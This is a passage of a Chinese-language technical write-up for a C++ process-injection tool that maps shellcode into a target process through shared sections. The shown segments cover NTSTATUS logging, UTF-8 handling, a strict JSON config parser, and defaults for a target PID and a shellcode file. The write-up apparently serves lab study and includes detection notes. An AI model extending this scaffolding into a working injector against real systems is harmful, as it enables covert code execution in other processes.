// 以及配置校验与日志输出共用的文本处理（UTF-8 合法性、宽窄字符串互转、msg 的 ASCII 转义）。
// 本段不调用任何会改变目标进程状态的 API；返回值只影响日志文本与退出码选择。

// 常见 NTSTATUS 短名；未列出者只输出十六进制，不猜测含义
static std::string nt_status_name(LONG st) {
    // 按 32 位无符号值匹配：错误码最高位为 1，按位模式比较可避免符号扩展带来的差异
    switch (static_cast<uint32_t>(st)) {
        // 成功；以及访问冲突、句柄/参数非法、内存不足、地址冲突、拒绝访问、缓冲区不足
        case 0x00000000u: return "STATUS_SUCCESS";
        case 0xC0000005u: return "STATUS_ACCESS_VIOLATION";
        case 0xC0000008u: return "STATUS_INVALID_HANDLE";
        case 0xC000000Du: return "STATUS_INVALID_PARAMETER";
        case 0xC0000017u: return "STATUS_NO_MEMORY";
        case 0xC0000018u: return "STATUS_CONFLICTING_ADDRESSES";
        case 0xC0000022u: return "STATUS_ACCESS_DENIED";
        case 0xC0000023u: return "STATUS_BUFFER_TOO_SMALL";
        case 0xC0000045u: return "STATUS_INVALID_PAGE_PROTECTION";
        case 0xC000007Au: return "STATUS_PROCEDURE_NOT_FOUND";
        case 0xC00000BBu: return "STATUS_NOT_SUPPORTED";
        case 0xC0000141u: return "STATUS_INVALID_ADDRESS";
        // 表外状态只回空串，调用方只打印十六进制值，不猜测含义
        default: return "";
    }
}
// nt_status_exit：把 NTSTATUS 映射为 D02 退出码。输入 st 为调用返回状态；
// 返回 4（拒绝访问）、3（参数或页保护非法）或 2（其余失败，含状态为成功但调用方仍判失败的情形）。
static int nt_status_exit(LONG st) {
    uint32_t u = static_cast<uint32_t>(st);
    if (u == 0xC0000022u) return 4; // STATUS_ACCESS_DENIED -> E_PERM
    if (u == 0xC000000Du || u == 0xC0000045u) return 3; // 参数非法 / 页保护不兼容 -> E_VERIFY
    return 2; // 其他状态统一按 E_INTERNAL 处理
}
// nt_status_short：返回与 nt_status_exit 对应的 D02 错误短码字符串，供日志 err 字段使用；
// 输入 st 为 NTSTATUS；返回 "E_PERM"、"E_VERIFY" 或 "E_INTERNAL"，无失败分支。
static const char* nt_status_short(LONG st) {
    int e = nt_status_exit(st);
    return e == 4 ? "E_PERM" : (e == 3 ? "E_VERIFY" : "E_INTERNAL");
}
// nt_status_text：拼出日志用的 "status=0xC0000022 STATUS_ACCESS_DENIED" 文本；
// 输入 st 为 NTSTATUS，表外状态只输出十六进制段，无失败分支。
static std::string nt_status_text(LONG st) {
    std::string n = nt_status_name(st);
    return "status=" + hex_u32(static_cast<uint32_t>(st)) + (n.empty() ? "" : " " + n);
}
struct Logger; // 前向声明：NTSTATUS 错误日志辅助函数在 Logger 定义后实现
// emit_nt_fail 前向声明：本段只给签名，定义在第 3 段（需先有 Logger::emit）；入参为日志器、事件名、
// 失败动作标签与 NTSTATUS，可选 extra 追加视图基址/大小等上下文；无返回值，失败信息由 Logger 写 stderr。
static void emit_nt_fail(const Logger& log, const char* event, const std::string& label, LONG st,
                         const std::string& extra = "");

// ---------- 2. UTF-8 与 JSON Lines 日志 ----------
// is_valid_utf8：按 RFC 3629 逐字节校验字符串是否为合法 UTF-8，供配置文件内容校验使用。
// 输入 s 为待校验字节串；返回 true 表示合法，false 表示含非法起始字节、截断序列、孤立续字节、
// overlong 编码、UTF-16 代理区码点或超过 U+10FFFF 的码点。
static bool is_valid_utf8(const std::string& s) {
    size_t i = 0, n = s.size();
    while (i < n) {
        // ASCII 单字节直接通过，这是配置文件里绝大多数内容的情形
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80u) { ++i; continue; }
        // 依据首字节范围判定多字节序列长度：C2–DF 为 2 字节，E0–EF 为 3 字节，F0–F4 为 4 字节；
        // 其余（C0/C1 会构成 overlong，F5 以上越界）长度记 0，直接判非法
        size_t len = (c >= 0xC2u && c <= 0xDFu) ? 2 : (c >= 0xE0u && c <= 0xEFu) ? 3
                   : (c >= 0xF0u && c <= 0xF4u) ? 4 : 0;
        if (!len || i + len > n) return false; // 非法首字节或尾部截断
        // 后续每个字节必须是 10xxxxxx 形式的续字节，否则序列非法
        for (size_t k = 1; k < len; ++k)
            if ((static_cast<unsigned char>(s[i + k]) & 0xC0u) != 0x80u) return false;
        unsigned char c1 = static_cast<unsigned char>(s[i + 1]);
        // 拒绝 overlong、UTF-16 代理区与超过 U+10FFFF
        // E0 后首续字节须 >=A0 防 overlong；ED 后须 <A0 避开代理区；F0 后须 >=90 防 overlong；F4 后须 <=8F 防越界
        if ((len == 3 && ((c == 0xE0u && c1 < 0xA0u) || (c == 0xEDu && c1 >= 0xA0u))) ||
            (len == 4 && ((c == 0xF0u && c1 < 0x90u) || (c == 0xF4u && c1 > 0x8Fu)))) return false;
        i += len;
    }
    return true;
}
// wide_from_utf8：把 UTF-8 字节串转成 UTF-16 宽字符串（路径参数需要宽字符版本 API）。
// 输入 s 为 UTF-8 串；返回转换结果，空输入或转换失败（含非法序列、内存不足）返回空串，
// 调用方以空串作为路径无效的判定依据并退出 1（E_ARG）。
static std::wstring wide_from_utf8(const std::string& s) {
    if (s.empty()) return std::wstring();
    // 第一遍只问长度：MB_ERR_INVALID_CHARS 让非法 UTF-8 直接失败返回 0
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return std::wstring();
    // 第二遍按已得长度写入缓冲区；失败分支已在上面拦下，这里不再检查返回值
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), static_cast<int>(s.size()), &w[0], n);
    return w;
}
// utf8_from_wide：把 UTF-16 宽字符串转回 UTF-8，用于把命令行/环境变量的宽字符值变成日志与比较用的窄串。
// 输入 w 为宽串；返回 UTF-8 结果，空输入或转换失败（含未配对代理项）返回空串。
static std::string utf8_from_wide(const std::wstring& w) {
    if (w.empty()) return std::string();
    // 先取所需字节数；WC_ERR_INVALID_CHARS 使非法代理项返回 0
    int n = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.c_str(), static_cast<int>(w.size()), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return std::string();
    // 第二遍写入结果缓冲区
    std::string s(static_cast<size_t>(n), '\0');
    WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.c_str(), static_cast<int>(w.size()), &s[0], n, nullptr, nullptr);
    return s;
}
// json_escape_ascii：把 msg/err 文本转义成可安全嵌入 JSON 字符串的 ASCII 片段。
// 输入 s 为原始文本；返回转义结果，超过 240 字节即截断（配合整行 4 KiB 上限），
// 非 ASCII 字节替换为 '?'，控制字符写成 \u00XX；不产生日志、不失败。
static std::string json_escape_ascii(const std::string& s) { // msg/err 只用 ASCII，限长 <=240 字节
    std::string o;
    for (size_t i = 0; i < s.size() && o.size() < 240; ++i) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        // 双引号与反斜杠是 JSON 字符串的语法字符，必须加反斜杠转义
        if (c == '"') o += "\\\"";
        else if (c == '\\') o += "\\\\";
        // 0x00–0x1F 控制字符（含换行）写成 \u00XX，保证每条日志仍是单行 JSON
        else if (c < 0x20u) { char b[8]; std::snprintf(b, sizeof(b), "\\u%04X", static_cast<unsigned>(c)); o += b; }
        // 其余可打印 ASCII 原样输出；非 ASCII 字节替换为 '?'，避免日志出现多字节乱码
        else if (c < 0x80u) o += static_cast<char>(c);
        else o += '?';
    }
    return o;
}
```
条件：见卡头前提；本段纯内存字符串与状态码处理，无额外前提。
检测/噪声：无独立行为，随主流程（配置合并与日志输出）触发；不产生系统遥测。

### 3. 日志级别、Logger 与 NTSTATUS 失败日志

本段实现 D02 第 4 节的 JSON Lines 日志器：固定字段每行必出，可选 `err`、`bytes`、`duration_ms` 仅在传入时追加，整行限 4 KiB，写到 `stderr` 并立即刷新。`level_rank` 为阈值过滤提供序号，未知级别返回 `-1`，由配置加载阶段据此退出 1；`emit_nt_fail` 把 ntdll 失败状态统一写成 `ERROR` 日志，`rc` 与 `err` 取第 2 段的映射。日志器不写文件、不联网，格式化异常只可能来自内存分配，由 `wmain` 兜底为退出码 2。

```cpp
// Section映射注入.cpp 第 3/11 段：日志级别、Logger 与 NTSTATUS 失败日志
// 本段实现 D02 第 4 节的 JSON Lines 日志器：固定字段每行必出，可选 err/bytes/duration_ms 仅在适用时追加；
// 输出固定写 stderr，不写文件、不联网。同时给出第 2 段前向声明的 emit_nt_fail 定义。
// 失败分支：日志器本身不返回错误；唯一可能的异常来自内存分配（注入阶段的异常由 wmain 的 catch 兜底为退出码 2）。

// level_rank：把日志级别字符串映射为 0..3 的序号，供阈值过滤比较；未知级别返回 -1，调用方据此退出 1（E_ARG）。
static int level_rank(const std::string& lv) {
    if (lv == "DEBUG") return 0; if (lv == "INFO") return 1;
    if (lv == "WARN") return 2; if (lv == "ERROR") return 3; return -1;
}
// Logger：日志器状态与输出函数。threshold 为最低输出级别序号（默认 1=INFO，由配置加载阶段写入）。
struct Logger { // D02 第 4 节：固定字段每行必出，可选字段不适用时省略
    int threshold = 1;
    // emit：输出一条 JSON Lines 日志到 stderr。level/event 为级别与事件名，rc 为退出码或 0，msg 为单行说明；
    // err、bytes、duration_ms 三个可选字段以默认值表示“不输出”（err 空串，bytes/ms 为 -1）。
    // 返回 void，无失败分支；级别低于 threshold 时直接丢弃，不产生输出。
    void emit(const char* level, const char* event, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1, long long ms = -1) const {
        // 阈值过滤：低于当前 log_level 的事件不写，避免 DEBUG 细节污染常规日志
        if (level_rank(level) < threshold) return;
        SYSTEMTIME st{}; GetSystemTime(&st); // UTC
        // 拼时间戳：RFC 3339 UTC 毫秒格式 yyyy-MM-ddTHH:mm:ss.mmmZ，不足位补 0
        std::ostringstream ts;
        ts << std::setfill('0') << std::setw(4) << st.wYear << '-' << std::setw(2) << st.wMonth
           << '-' << std::setw(2) << st.wDay << 'T' << std::setw(2) << st.wHour << ':'
           << std::setw(2) << st.wMinute << ':' << std::setw(2) << st.wSecond << '.'
           << std::setw(3) << st.wMilliseconds << 'Z';
        // 先拼固定字段：ts、level、component（固定 sectioninject）、event、session_id/task_id（本卡为空串）、rc、msg
        std::string line = "{\"ts\":\"" + ts.str() + "\",\"level\":\"" + level +
            "\",\"component\":\"sectioninject\",\"event\":\"" + event +
            "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
            ",\"msg\":\"" + json_escape_ascii(msg) + "\"";
        // 可选字段：只有调用方显式传入（err 非空、bytes>=0、ms>=0）才追加，顺序固定 err -> bytes -> duration_ms
        if (!err.empty()) line += ",\"err\":\"" + json_escape_ascii(err) + "\"";
        if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
        if (ms >= 0) line += ",\"duration_ms\":" + std::to_string(ms);
        line += "}\n";
        // 整行硬限 4 KiB：超长时截到 4095 字节（可能截掉行尾的 } 与换行），正常长度不会触发
        if (line.size() > 4096) line.resize(4095); // 单条 <=4 KiB
        // 写 stderr 并立即 flush，进程崩溃或超时退出时已输出的日志不留在缓冲区
        std::fputs(line.c_str(), stderr); std::fflush(stderr);
    }
};
// emit_nt_fail：把 ntdll 调用失败的 NTSTATUS 统一写成一条 ERROR 日志。
// 输入 log 为日志器，event 为事件名（如 section.create_fail），label 为失败动作描述，st 为返回状态，
// extra 为附加上下文（视图基址、大小等，可为空）；返回 void。级别为 ERROR，rc 由 nt_status_exit 决定，
// err 字段写「短码: 标签」，与 D02 第 5.2 节错误短码对应。
static void emit_nt_fail(const Logger& log, const char* event, const std::string& label, LONG st,
                         const std::string& extra) {
    log.emit("ERROR", event, nt_status_exit(st),
             label + " failed: " + nt_status_text(st) + (extra.empty() ? "" : " " + extra),
             std::string(nt_status_short(st)) + ": " + label);
}
```
条件：见卡头前提；本段另需 `stderr` 可写（被重定向到文件时由调用方 shell 创建该文件）。
检测/噪声：日志为本程序自产记录，不是系统遥测；每条一行 JSON 写到 `stderr`，不含载荷字节、令牌与凭据，但含 PID、视图地址、线程 ID 等操作留痕。

### 4. JsonValue 与 JsonParser（严格 JSON 对象解析）

本段是只读配置文本的严格 JSON 解析器：`JsonValue` 只区分字符串、数字与其他，`JsonParser` 单遍扫描并校验字符串转义（含代理对合成）、数字文法、数组与嵌套对象的完整语法。输入为整份配置文本，输出为顶层对象的键值映射与错误描述；顶层非对象、重复键、语法错误、尾随内容都返回 `false`，由第 6 段记 `E_JSON` 并退出 3。数组与嵌套对象只校验不保留，因为配置只读取顶层三个字段。

```cpp
// Section映射注入.cpp 第 4/11 段：JsonValue 与 JsonParser（严格 JSON 对象解析）
// 本段实现 RFC 8259 的严格解析子集，只用于读取配置文件的顶层对象：拒绝重复键、顶层非对象与尾随内容
// （UTF-8 BOM 已在第 6 段 read_config_file 中检查）。输入为整份配置文本，输出为 map<string, JsonValue>；
// 失败不抛异常，parse_object 返回 false 并在 err 中给出原因，由 read_config_file 记 E_JSON 日志并退出 3。

// ---------- 3. 严格 JSON 对象解析（RFC 8259；拒绝 BOM、重复键、尾随内容） ----------
// JsonValue：解析结果的最小表示，只区分字符串、数字与其他（布尔/空/数组/对象）。
// kind 供上层做类型校验（target_pid 必须是 Number、log_level 必须是 String）；text 保存原始文本，
// 数字保留原始字面量，再由 parse_u32_decimal 做严格十进制校验，避免负数、小数或溢出被误接受。
struct JsonValue { enum Kind { String, Number, Other } kind = Other; std::string text; };
// JsonParser：单遍扫描解析器。s_ 引用外部配置文本（不拷贝），i_ 为当前字节游标，err_ 保存最近一次内部错误；
// 各成员函数失败时返回 false，错误文本经 parse_object 的 err 参数带出；不修改外部文本、不产生日志。
class JsonParser {
    const std::string& s_; size_t i_ = 0; std::string err_;
    // skip_ws：跳过 RFC 8259 允许的四种空白（空格、制表、回车、换行）；无返回值、无失败分支。
    void skip_ws() { while (i_ < s_.size() && (s_[i_] == ' ' || s_[i_] == '\t' || s_[i_] == '\r' || s_[i_] == '\n')) ++i_; }
    // hex4：从当前游标读取 4 位十六进制数并写入 out（用于 \uXXXX 转义）。
    // 返回 true 表示 4 位均合法且游标前进 4；剩余不足或含非十六进制字符返回 false。
    bool hex4(uint32_t& out) {
        if (i_ + 4 > s_.size()) return false; // 剩余不足 4 字节，转义被截断
        out = 0;
        // 逐位累加：每读一位左移 4 位，再按 0–9 / a–f / A–F 取数值；其他字符立即判失败
        for (int k = 0; k < 4; ++k) {
            char c = s_[i_++]; out <<= 4;
            if (c >= '0' && c <= '9') out |= static_cast<uint32_t>(c - '0');
            else if (c >= 'a' && c <= 'f') out |= static_cast<uint32_t>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') out |= static_cast<uint32_t>(c - 'A' + 10);
            else return false;
        }
        return true;
    }
    // append_utf8：把 Unicode 码点按 UTF-8 编码追加到 o；输入 cp 已由 parse_string 校验为合法标量值，
    // 这里按码点范围（1/2/3/4 字节）选编码模板；无返回值、无失败分支。
    static void append_utf8(std::string& o, uint32_t cp) {
        if (cp <= 0x7Fu) o += static_cast<char>(cp);
        else if (cp <= 0x7FFu) { o += static_cast<char>(0xC0u | (cp >> 6)); o += static_cast<char>(0x80u | (cp & 0x3Fu)); }
        else if (cp <= 0xFFFFu) { o += static_cast<char>(0xE0u | (cp >> 12)); o += static_cast<char>(0x80u | ((cp >> 6) & 0x3Fu)); o += static_cast<char>(0x80u | (cp & 0x3Fu)); }
        else { o += static_cast<char>(0xF0u | (cp >> 18)); o += static_cast<char>(0x80u | ((cp >> 12) & 0x3Fu)); o += static_cast<char>(0x80u | ((cp >> 6) & 0x3Fu)); o += static_cast<char>(0x80u | (cp & 0x3Fu)); }
    }
    // parse_string：解析一个 JSON 字符串字面量，把解码后的 UTF-8 字节串输出到 o。
    // 返回 true 表示读到闭合双引号并成功解码；失败返回 false 并写 err_（缺引号、原始控制字符、未知转义、
    // 坏 \u 转义、孤立代理项、字符串未闭合）。原始控制字符 <0x20 按 RFC 8259 拒绝。
    bool parse_string(std::string& o) {
        // 必须以双引号开头；游标越界或首字符不是引号都判失败
        if (i_ >= s_.size() || s_[i_] != '"') { err_ = "expected string"; return false; }
        ++i_; o.clear();
        // 主循环逐字节扫描，直到遇到未转义的闭合引号
        while (i_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[i_++]);
            if (c == '"') return true;
            if (c < 0x20u) { err_ = "raw control char"; return false; } // 原始控制字符必须转义
            if (c != '\\') { o += static_cast<char>(c); continue; } // 普通字节（含 UTF-8 多字节）原样保留
            // 反斜杠后必须是合法转义字符；字符串在转义中途结束视为未终止
            if (i_ >= s_.size()) { err_ = "unterminated escape"; return false; }
            char e = s_[i_++];
            switch (e) {
                // 单字符转义：\" \\ \/ 以及 \b \f \n \r \t 各自还原为对应字符
                case '"': o += '"'; break; case '\\': o += '\\'; break; case '/': o += '/'; break;
                case 'b': o += '\b'; break; case 'f': o += '\f'; break; case 'n': o += '\n'; break;
                case 'r': o += '\r'; break; case 't': o += '\t'; break;
                case 'u': {
                    // \uXXXX：先读 4 位十六进制得到码点 cp
                    uint32_t cp = 0;
                    if (!hex4(cp)) { err_ = "bad \\u escape"; return false; }
                    if (cp >= 0xD800u && cp <= 0xDBFFu) { // 高代理项必须配低代理项
                        // 高代理项后必须紧跟 \uDC00–\uDFFF 的低代理项，二者合成 U+10000 以上码点
                        if (i_ + 2 > s_.size() || s_[i_] != '\\' || s_[i_ + 1] != 'u') { err_ = "unpaired high surrogate"; return false; }
                        i_ += 2; uint32_t lo = 0;
                        if (!hex4(lo) || lo < 0xDC00u || lo > 0xDFFFu) { err_ = "bad low surrogate"; return false; }
                        cp = 0x10000u + ((cp - 0xD800u) << 10) + (lo - 0xDC00u);
                    } else if (cp >= 0xDC00u && cp <= 0xDFFFu) { err_ = "unpaired low surrogate"; return false; }
                    // 合成后的码点编码为 UTF-8 追加到输出
                    append_utf8(o, cp); break;
                }
                // 其余转义字符一律拒绝
                default: err_ = "unknown escape"; return false;
            }
        }
        err_ = "unterminated string"; return false; // 扫到文本末尾仍未遇到闭合引号
    }
    // parse_number：解析 JSON 数字字面量，按 RFC 8259 文法校验并保留原始文本到 o。
    // 返回 true 表示数字完整且游标停在数字之后；失败返回 false 并写 err_（负号后无数字、前导零后接数字、
    // 小数点后无数字、指数后无数字）。本函数只做语法校验，数值范围由上层按字段再做严格十进制解析。
    bool parse_number(std::string& o) {
        size_t st = i_; // 记录起始位置，成功后用 substr 原样取出数字文本
        if (i_ < s_.size() && s_[i_] == '-') ++i_; // 可选负号
        if (i_ >= s_.size()) { err_ = "bad number"; return false; }
        // 整数部分：单个 0 后不得再跟数字（禁止前导零）；1–9 开头则连续吃数字
        if (s_[i_] == '0') ++i_;
        else if (s_[i_] >= '1' && s_[i_] <= '9') { while (i_ < s_.size() && s_[i_] >= '0' && s_[i_] <= '9') ++i_; }
        else { err_ = "bad number"; return false; }
        // 可选小数部分：小数点后必须至少一位数字
        if (i_ < s_.size() && s_[i_] == '.') {
            ++i_;
            if (i_ >= s_.size() || s_[i_] < '0' || s_[i_] > '9') { err_ = "bad fraction"; return false; }
            while (i_ < s_.size() && s_[i_] >= '0' && s_[i_] <= '9') ++i_;
        }
        // 可选指数部分：e/E 后可带正负号，但必须至少一位数字
        if (i_ < s_.size() && (s_[i_] == 'e' || s_[i_] == 'E')) {
            ++i_;
            if (i_ < s_.size() && (s_[i_] == '+' || s_[i_] == '-')) ++i_;
            if (i_ >= s_.size() || s_[i_] < '0' || s_[i_] > '9') { err_ = "bad exponent"; return false; }
            while (i_ < s_.size() && s_[i_] >= '0' && s_[i_] <= '9') ++i_;
        }
        o = s_.substr(st, i_ - st); return true; // 原样保存字面量，供上层做整数范围校验
    }
    // literal：匹配 true/false/null 三个字面量之一。输入 t 为期望字面量；返回 true 且游标前进 len 表示匹配，
    // 否则写 err_ 并返回 false，不移动游标。
    bool literal(const char* t) { size_t n = std::strlen(t); if (s_.compare(i_, n, t) != 0) { err_ = "bad literal"; return false; } i_ += n; return true; }
    // parse_value：解析任意 JSON 值并写入 v（字符串/数字记录 kind 与文本，布尔/空/数组/对象统一记 Other）。
    // 输入 v 为输出参数；返回 true 表示语法完整，false 表示值缺失、字面量错误、数组/对象未闭合或分隔符错误，
    // 失败原因写 err_。数组与嵌套对象只做完整语法校验、不保留内部结构，因为配置只读取顶层三个字段。
    bool parse_value(JsonValue& v) { // 标量/数组/嵌套对象均做完整语法校验
        skip_ws();
        if (i_ >= s_.size()) { err_ = "missing value"; return false; }
        char c = s_[i_];
        // 字符串与数字分别交给对应解析函数，并记录类型供上层校验
        if (c == '"') { v.kind = JsonValue::String; return parse_string(v.text); }
        if (c == '-' || (c >= '0' && c <= '9')) { v.kind = JsonValue::Number; return parse_number(v.text); }
        // 三个字面量直接匹配，匹配成功后类型记为 Other、不保留文本
        if (c == 't' && literal("true")) { v.kind = JsonValue::Other; return true; }
        if (c == 'f' && literal("false")) { v.kind = JsonValue::Other; return true; }
        if (c == 'n' && literal("null")) { v.kind = JsonValue::Other; return true; }
        // 数组或对象：记下对应的闭合符，空容器（[] / {}）立即成功返回
        if (c == '[' || c == '{') {
            char close = (c == '[') ? ']' : '}'; ++i_; skip_ws();
            if (i_ < s_.size() && s_[i_] == close) { ++i_; v.kind = JsonValue::Other; return true; }
            // 非空容器循环解析元素：对象元素先读键字符串与冒号，数组元素直接解析值
            for (;;) {
                if (close == '}') { std::string k; if (!parse_string(k)) return false; skip_ws();
                    if (i_ >= s_.size() || s_[i_] != ':') { err_ = "expected ':'"; return false; } ++i_; }
                JsonValue d; if (!parse_value(d)) return false;
                skip_ws();
                // 元素后是逗号则继续下一个；是闭合符则容器结束；其他情况报分隔符错误
                if (i_ < s_.size() && s_[i_] == ',') { ++i_; continue; }
                if (i_ < s_.size() && s_[i_] == close) { ++i_; v.kind = JsonValue::Other; return true; }
                err_ = std::string("expected ',' or '") + close + "'"; return false;
            }
        }
        err_ = "unexpected value start"; return false; // 首字符不属于任何合法 JSON 值
    }
public:
    // 构造函数：只保存文本引用与初始游标，不解析、不校验、不失败。
    explicit JsonParser(const std::string& s) : s_(s) {}
    // parse_object：解析顶层对象到 out，供配置层按字段名取值。
    // 输入 out 为输出映射（键 -> JsonValue），err 为错误描述输出；返回 true 表示顶层是对象、键无重复且
    // 对象结束后无多余内容。失败分支：顶层非对象、字符串语法错误、重复键、缺冒号、值语法错误、尾随内容，
    // 均在 err 写入原因并返回 false；调用方随后退出 3（E_JSON），已写入 out 的部分条目一并丢弃。
    bool parse_object(std::map<std::string, JsonValue>& out, std::string& err) {
        skip_ws();
        // 顶层必须是 '{'，数组或标量一律拒绝
        if (i_ >= s_.size() || s_[i_] != '{') { err = "top-level is not an object"; return false; }
        ++i_; skip_ws();
        // 空对象直接通过；否则逐对解析 "键": 值
        if (i_ < s_.size() && s_[i_] == '}') ++i_;
        else for (;;) {
            // 键必须是字符串，且不得与此前已解析的键重复（重复键直接判错，不采用“后者覆盖”语义）
            std::string k; if (!parse_string(k)) { err = err_; return false; }
            if (out.find(k) != out.end()) { err = "duplicate key"; return false; }
            skip_ws();
            // 键后必须是冒号，再跟一个任意 JSON 值
            if (i_ >= s_.size() || s_[i_] != ':') { err = "expected ':'"; return false; }
            ++i_; JsonValue v; if (!parse_value(v)) { err = err_; return false; }
            out.emplace(std::move(k), std::move(v));
            skip_ws();
            // 逗号继续下一对；右花括号结束对象；其他字符报分隔符错误
            if (i_ < s_.size() && s_[i_] == ',') { ++i_; continue; }
            if (i_ < s_.size() && s_[i_] == '}') { ++i_; break; }
            err = "expected ',' or '}'"; return false;
        }
        // 对象结束后只允许空白；出现任何其他字节都按尾随内容拒绝
        skip_ws();
        if (i_ != s_.size()) { err = "trailing content after object"; return false; }
        return true;
    }
};
```
条件：见卡头前提；本段另需输入文本已通过 UTF-8 校验（由第 6 段在调用前完成）。
检测/噪声：无独立行为，随主流程（配置文件读取与校验）触发；只读内存中的配置文本，不产生系统遥测。

### 5. 配置宏、Options 与基础读取辅助

本段给出四层配置的编译期默认宏、`Options` 选项结构与 `FileGuard` 句柄守卫，并实现三个基础辅助：严格十进制 `uint32` 解析（拒绝符号、空白与溢出）、环境变量宽字符读取、文件分块读至 EOF。输入为字符串、环境变量名或已打开句柄，输出为解析值、宽字符串或布尔结果；非法输入只返回 `false` 或空串，不记日志、不抛异常，由调用方决定退出码。本段只读本机状态，不触碰目标进程。

```cpp
// Section映射注入.cpp 第 5/11 段：配置宏、Options 与基础读取辅助
// 本段定义四层配置的编译期默认宏（命令行 > CSKF_* 环境变量 > JSON > 宏）与 Options 选项结构，
// 并给出三个读取辅助：严格十进制解析、环境变量读取、文件分块读至 EOF。本段函数只读本机状态，不改目标进程。
// 失败分支：辅助函数以 false 或空串表示失败，不写日志；退出码由第 8 段的合并流程按来源决定（1 或 3）。

// ---------- 4. 配置四层合并（命令行 > 环境变量 > JSON > 编译期宏） ----------
// 四个编译期默认宏：均用 #ifndef 包裹，允许在 cl 命令行用 /D 覆盖（见卡首“配置、占位符与日志”示例）；
// 未覆盖时取卡头占位符表的默认值（D02 第 2 节），只是隔离靶场示例值，不是可部署配置。
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234u
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
// Options：一次运行的全部可配置项与开关。各字段初值来自上面四个宏或卡内固定默认值；
// pid/shellcode_file/config_file/log_level 会被 JSON、环境变量、命令行依次覆盖，mode/wait_ms/selftest/help 只从命令行读取。
struct Options {
    uint32_t pid = CSKF_TARGET_PID_DEFAULT;
    std::wstring shellcode_file, config_file; // 宽字符路径：供 CreateFileW 直接使用
    std::string log_level = CSKF_LOG_LEVEL_DEFAULT, mode = "rw-then-rx"; // mode 默认 rw-then-rx（目标视图 RX）
    uint32_t wait_ms = 5000; // 等待远程线程结束的超时毫秒数，命令行 --wait-ms 可改（100..600000）
    bool selftest = false, help = false; // --selftest 只做离线自检；--help 打印用法后退出 0
};
// FileGuard：句柄 RAII 守卫，析构时关闭非空且非 INVALID_HANDLE_VALUE 的句柄，保证提前 return 的失败分支不漏关句柄。
struct FileGuard { HANDLE h; ~FileGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); } };

// parse_u32_decimal：严格十进制解析无符号 32 位整数。输入 s 为待解析文本，out 为输出值；
// 返回 true 表示全部字符均为 0–9 且数值不超过 uint32 上限；空串、含正负号/空白/十六进制前缀或溢出均返回 false，
// 此时不写 out。用于 --pid、--wait-ms、JSON target_pid 与环境变量 CSKF_TARGET_PID。
static bool parse_u32_decimal(const std::string& s, uint32_t& out) { // 严格十进制，拒绝符号/空白/溢出
    if (s.empty()) return false;
    uint64_t v = 0;
    // 逐字符累加并即时检查溢出：超过 uint32 上限立即失败，避免回绕成看似合法的 PID
    for (char c : s) {
        if (c < '0' || c > '9') return false;
        v = v * 10u + static_cast<uint64_t>(c - '0');
        if (v > std::numeric_limits<uint32_t>::max()) return false;
    }
    out = static_cast<uint32_t>(v); return true; // 仅在完全合法时写 out
}
// get_env_wide：读取环境变量的宽字符值。输入 name 为变量名（如 L"CSKF_TARGET_PID"）；
// 返回变量值，未设置、值为空或第二次读取失败时返回空串，调用方以空串表示“该层未提供值”。
static std::wstring get_env_wide(const wchar_t* name) {
    // 第一遍传 nullptr 问所需字符数（含结尾 NUL）；返回 0 表示不存在或为空，直接返回空串
    DWORD n = GetEnvironmentVariableW(name, nullptr, 0);
    if (n == 0) return std::wstring();
    // 按所需长度开缓冲区再读一遍；got 为不含 NUL 的字符数，got>=n 说明期间变量被改长，按未设置处理
    std::wstring b(static_cast<size_t>(n), L'\0');
    DWORD got = GetEnvironmentVariableW(name, &b[0], n);
    if (got == 0 || got >= n) return std::wstring();
    b.resize(static_cast<size_t>(got)); return b;
}
// read_all_file：从当前文件位置循环读到 EOF，把全部字节追加到 out。输入 h 为已打开的只读句柄，out 为输出缓冲；
// 返回 true 表示读到 EOF，false 表示某次 ReadFile 失败（错误码由调用方读取，本函数不记日志）。
static bool read_all_file(HANDLE h, std::string& out) { // 分块读至 EOF
    out.clear(); char buf[65536]; // 64 KiB 栈缓冲：配置文件上限 1 MiB，循环次数有限
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr)) return false; // I/O 错误
        if (got == 0) return true; // 读到 EOF，正常结束
        out.append(buf, got);
    }
}
```
条件：见卡头前提；本段另需进程可读环境变量与命令行（只读）。
检测/噪声：无独立行为，随主流程（四层配置合并）触发；只读取环境变量与选项初值，不写环境、不打开文件。

### 6. 配置文件读取与校验（read_config_file）

本段读取并校验 JSON 配置文件：先按 `explicit_path` 区分“显式指定不可读即退出 1”与“默认路径不存在则跳过”，再检查大小 ≤1 MiB、无 UTF-8 BOM、内容为合法 UTF-8、顶层对象可解析，并统计未知字段数量。输出为 `out` 中的键值映射与 `unknown` 计数；不合规内容记 `config.load` 并返回 3（`E_JSON`）。未知字段忽略并只计数，不打印字段值；读取失败按 `E_ARG`（退出码 1）处理。

```cpp
// Section映射注入.cpp 第 6/11 段：配置文件读取与校验（read_config_file）
// read_config_file 读取 JSON 配置文件并解析顶层对象：检查大小 <=1 MiB、无 UTF-8 BOM、内容为合法 UTF-8、
// 顶层为对象且无重复键，同时统计未知字段数量（只计数、不打印字段值）。
